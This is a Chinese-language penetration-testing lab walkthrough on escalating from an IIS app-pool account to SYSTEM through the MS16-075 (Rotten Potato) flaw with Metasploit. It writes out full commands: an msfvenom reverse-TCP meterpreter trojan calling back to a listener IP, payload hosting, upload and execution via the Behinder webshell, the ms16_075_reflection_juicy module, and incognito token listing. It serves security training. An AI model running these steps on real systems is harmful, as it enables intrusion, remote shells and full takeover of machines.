---
title: "利用 Windows MS16-075 漏洞进行提权"
date: 2026-08-30T09:00:00+08:00
categories: ["渗透测试"]
tags: ["渗透测试", "提权", "Windows漏洞"]
description: "通过使用Metasploit的ms16-075漏洞模块成功由低权限用户提权为SYSTEM用户，了解并掌握如何使用Metasploit模块进行提权。"
---

> 注：本文部分配图在原始文档或实验环境中已不可用，仅保留可用的本地配图与文字。

## 【实验目的】

通过使用Meatasploit的ms16-075漏洞模块成功由低权限用户提权为SYSTEM用户，了解并掌握如何使用Meatasploit模块进行提权。

## 【知识点】

MS16-075

## 【实验原理】

Windows SMB 服务器特权提升漏洞（CVE漏洞编号：CVE-2016-3225）当攻击者转发适用于在同一计算机上运行的其他服务的身份验证请求时，Microsoft 服务器消息块 (SMB) 中存在特权提升漏洞，成功利用此漏洞的攻击者可以使用提升的特权执行任意代码。若要利用此漏洞，攻击者首先必须登录系统。然后，攻击者可以运行一个为利用此漏洞而经特殊设计的应用程序，从而控制受影响的系统。此更新通过更正Windows服务器消息块 (SMB) 服务器处理凭据转发请求的方式来修复此漏洞。

烂土豆(Rotten Potato) MS16-075 提权是一个本地提权，只针对本地用户，不支持域用户,当攻击者转发适用于在同一计算机上运行的其他服务的身份验证请求时，Microsoft 服务器消息块 (SMB) 中存在特权提升漏洞。成功利用此漏洞的攻击者可以使用提升的特权执行任意代码。攻击者登录系统后，运行一个经特殊设计的应用程序利用此漏洞，从而控制受影响的系统。

 影响版本：Windows 7、Windows 8.1、Windows 10、Windows Server 2008、Windows Server 2012 等，以上版本系统若未安装相应补丁，则大概率存在此漏洞。

## 【软件工具】

- 服务器：Windows Server 2008 1台；防火墙 1台；Kali Linux台；Windows 10 1台；
- 交换机/路由：交换机 2台；路由器 1台；
- 软件：冰蝎；Meatasploit；谷歌浏览器；

## 【实验拓扑】

![利用 Windows MS16-075 漏洞进行提权：【实验拓扑】 配图 1](/images/security/sec-c9f781ef8041.webp)

## 【实验预期】

1.使用Meatasploi生成windows木马并返回session ID。
2.使用Meatasploi的ms16-075模块进行提权。

## 【实验步骤】

#### 1.生成windows木马

登录实验拓扑左上方的【攻击机1-kali Linux】，用户名/密码：root/com.1234。右键单击虚拟机桌面空白处，在所弹出的快捷菜单中选择【Open Terminal Here】选项，在【攻击机1-kali Linux】中打开终端窗口，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：1.生成windows木马 配图 2](/images/security/sec-6beac2af503f.webp)

在所打开的终端窗口中，执行下述所给命令，生成基于Windows系统连接的木马程序，如下图所示。

```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=67.220.91.30 LPORT=4444 -f exe -a x64 >shell.exe
```

![利用 Windows MS16-075 漏洞进行提权：1.生成windows木马 配图 3](/images/security/sec-3695de1527c5.webp)

> 注：-p ：指定使用的payload为windows 64位的反向TCP连接。
>
> LHOST： 指定本机监听IP。
>
> LPORT ：指定本机监听端口。
>
> -a :指定为64位的程序
>
> -f 指定为exe，并生成名为shell.exe。

输入`msfconsole`命令并按下回车键，进入Metasploit控制台界面，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：1.生成windows木马 配图 4](/images/security/sec-bd79df8f6916.webp)

使用use参数选择指定模块，输入以下命令选择指定监听模块并按下回车，进入该模块如下图所示。

```
use exploit/multi/handler
```

![利用 Windows MS16-075 漏洞进行提权：1.生成windows木马 配图 5](/images/security/sec-945d24156b89.webp)

使用【option】或【show option】命令显示需填写的参数选项，本实验以【option】命令为例子输入命令并按下回车，本模块默认使用的payload为【generic/shell_reverse_tcp】，而本实验使用payload的是`windows/x64/meterpreter/reverse_tcp`，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：1.生成windows木马 配图 6](/images/security/sec-de9bd7e0da7d.webp)

输入以下命令并按回车，使用set命令，更改payload为windows/x64/meterpreter/reverse_tcp，并设置lhost参数值为67.220.91.30，如下图所示。

```
set payload windows/x64/meterpreter/reverse_tcp
set lhost 67.220.91.30
```

![利用 Windows MS16-075 漏洞进行提权：1.生成windows木马 配图 7](/images/security/sec-8b63113ad3b0.webp)

再次使用options命令，查看是否已设置正确，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：1.生成windows木马 配图 8](/images/security/sec-5b8c195bbb44.webp)

输入`exploit -j`命令并按回车，开启监听并在后台运行，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：1.生成windows木马 配图 9](/images/security/sec-465484f57d41.webp)

右键桌面，弹出的菜单栏中选择【Open Terminal Here】，打开操作机终端，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：1.生成windows木马 配图 10](/images/security/sec-6beac2af503f.webp)

输入以下命令并按回车，在攻击机1-kali Linux使用python3开启80端口，如下图所示。

```
python3 -m http.server 80
```

![利用 Windows MS16-075 漏洞进行提权：1.生成windows木马 配图 11](/images/security/sec-077ca8996ce1.webp)

### 2.执行windows木马并返回shell

#### （2）下载Windows木马

登录实验拓扑图左下方的【攻击机2-Windows】，选择并打开桌面的火狐浏览器，访问URL地址：http://67.220.91.30，可以发现页面显示中包含名为“shell.exe”的木马程序，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：（2）下载Windows木马 配图 12](/images/security/sec-e22120aee70d.webp)

点击shell.exe文件链接，对其进行下载保存。然后点击浏览器页面右上方的下载图标，所下载文件条目将被显示，继续点击条目中的文件夹样图标，即可在存储文件夹中查看到目标程序，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：（2）下载Windows木马 配图 13](/images/security/sec-47ff8f7aef4c.webp)

![利用 Windows MS16-075 漏洞进行提权：（2）下载Windows木马 配图 14](/images/security/sec-e419ab8c0f49.webp)

#### （3）利用漏洞上传Windows木马

选择并打开【攻击机2-Windows】桌面【工具】文件夹中的【Behinder.bat】冰蝎程序，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：（3）利用漏洞上传Windows木马 配图 15](/images/security/sec-428f5f5e3531.webp)

在已打开的冰蝎工具首页中，选择并双击已创建的Shell链接，对目标服务器进行连接，如下图所示，

![利用 Windows MS16-075 漏洞进行提权：（3）利用漏洞上传Windows木马 配图 16](/images/security/sec-edad360d0dbf.webp)

连接成功后，工具页面会跳转至【环境变量】模块信息窗口，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：（3）利用漏洞上传Windows木马 配图 17](/images/security/sec-fb92963271a9.webp)

接下来需要将用于提权提权攻击的木马文件上传至目标服务器。单击【文件管理】按钮，在文件管理窗口右上方点击【打开路径】，打开文件管理器，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：（3）利用漏洞上传Windows木马 配图 18](/images/security/sec-8481cc4f5ab1.webp)

右键下图空白区域，弹出菜单后选择【上传】选项，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：（3）利用漏洞上传Windows木马 配图 19](/images/security/sec-d61ace526848.webp)

弹出窗口选择需要上传桌面的shell.exe文件，单击【打开】按钮，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：（3）利用漏洞上传Windows木马 配图 20](/images/security/sec-d5545ab38b11.webp)

上传完成在该路径下出现shell.exe程序，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：（3）利用漏洞上传Windows木马 配图 21](/images/security/sec-37868f591a1b.webp)

为了能够使目标服务器与Kali Linux攻击建立会话连接并成功完成提权操作，需要通过命令执行的方式出发所上传的木马程序。点击【命令执行】按钮，进入命令执行窗口，并在下方终端中输入以下按回车，执行shell.exe木马程序，如下图所示。

```
D:\phpStudy4IIS\WWW\uploads\soft\231009\shell.exe
```

![利用 Windows MS16-075 漏洞进行提权：（3）利用漏洞上传Windows木马 配图 22](/images/security/sec-2cea0d893e63.webp)

> 注：执行的时候为程序为假死状态，请勿再对冰蝎窗口进行点击等操作。

### 3.利用Windows MS16-075漏洞进行提权

#### （2）返回session 1查看当前权限

切换至【攻击机1-kali Linux】虚拟机开启MSF控制台的终端窗口，此时可以发现Metasploit工具中返回了一个session，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：（2）返回session 1查看当前权限 配图 23](/images/security/sec-a8508c7452ef.webp)

建立会话连接后，按下回车键，然后执行sessions命令查看目标机器返回的具体的信息，可以查看到当前所获取session ID为1，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：（2）返回session 1查看当前权限 配图 24](/images/security/sec-923cc91558fc.webp)

执行`session 1`命，进入session ID为1的shell会话，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：（2）返回session 1查看当前权限 配图 25](/images/security/sec-531cee2223bc.webp)

进入meterpreter模块后，继续执行getuid命令，获取当前用户身份，此身份为“IIS APPPOOL\Dede”，身份权限较低，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：（2）返回session 1查看当前权限 配图 26](/images/security/sec-35fb8e27b43d.webp)

输入以下命令并按回车，调用Token令牌窃取插件，如下图所示。

```
use incognito
```

![利用 Windows MS16-075 漏洞进行提权：（2）返回session 1查看当前权限 配图 27](/images/security/sec-08e7e7c027bc.webp)

输入以下命令并按回车，查看当前用户拥有的Token令牌，如下图所示。

```
list_tokens -u
```

![利用 Windows MS16-075 漏洞进行提权：（2）返回session 1查看当前权限 配图 28](/images/security/sec-dd00a2faa670.webp)

使用background命令，使session ID 1会话在后台运行，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：（2）返回session 1查看当前权限 配图 29](/images/security/sec-318e28307efe.webp)

#### （3）ms16-075漏洞利用提权

使用search命令搜索ms16-075，可以发现其中包含一个内容为“exploit/windows/local/ms16_075_reflection_juicy”的攻击模块，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：（3）ms16-075漏洞利用提权 配图 30](/images/security/sec-e67333b77c83.webp)

执行下述所给命令，使用use命令调用ms16_075漏洞利用模块，如下图所示。

```
use exploit/windows/local/ms16_075_reflection_juicy
```

![利用 Windows MS16-075 漏洞进行提权：（3）ms16-075漏洞利用提权 配图 31](/images/security/sec-2aee5b551077.webp)

使用【option】或【show option】命令显示需填写的参数选项，本实验以【option】命令为例子输入命令并按下回车，在【Required】列表示为必填项，而在本模块中必填项为【SESSION】，如下图所示。

![利用 Windows MS16-075 漏洞进行提权：（3）ms16-075漏洞利用提权 配图 32](/images/security/sec-f78923c8108a.webp)

执行下述所给命令，设置session ID为1，并验证参数配置结果，如下图所示。

```
set session 1
```

![利用 Windows MS16-075 漏洞进行提权：（3）ms16-075漏洞利用提权 配图 33](/images/security/sec-f0c6037609cf.webp)

#### （4）提权成功

输入run命令并按下回车之后成功返回了一个session ID为2，漏洞利用成功，如下图所示。

输入getuid命令，查看session ID为2的当前用户身份是【NT AUTHORITY\SYSTEM】，则表示当前用户权限为SYSTEM最高权限，如下图所示。

输入以下命令并按回车，使用Token令牌窃取插件，如下图所示。

```
use incognito
```

输入以下命令并按回车，查看session ID为2当前用户拥有的Token令牌，session ID为2和session ID为1各自返回出当前用户拥有的Token令牌是不同的，如下图所示。

```
list_tokens -u
```

## 【实验结论】

通过上述实验操作，使用Meatasploit的ms16-075漏洞模块成功由低权限用户提权为SYSTEM用户，了解并掌握如何使用Meatasploit模块进行提权。
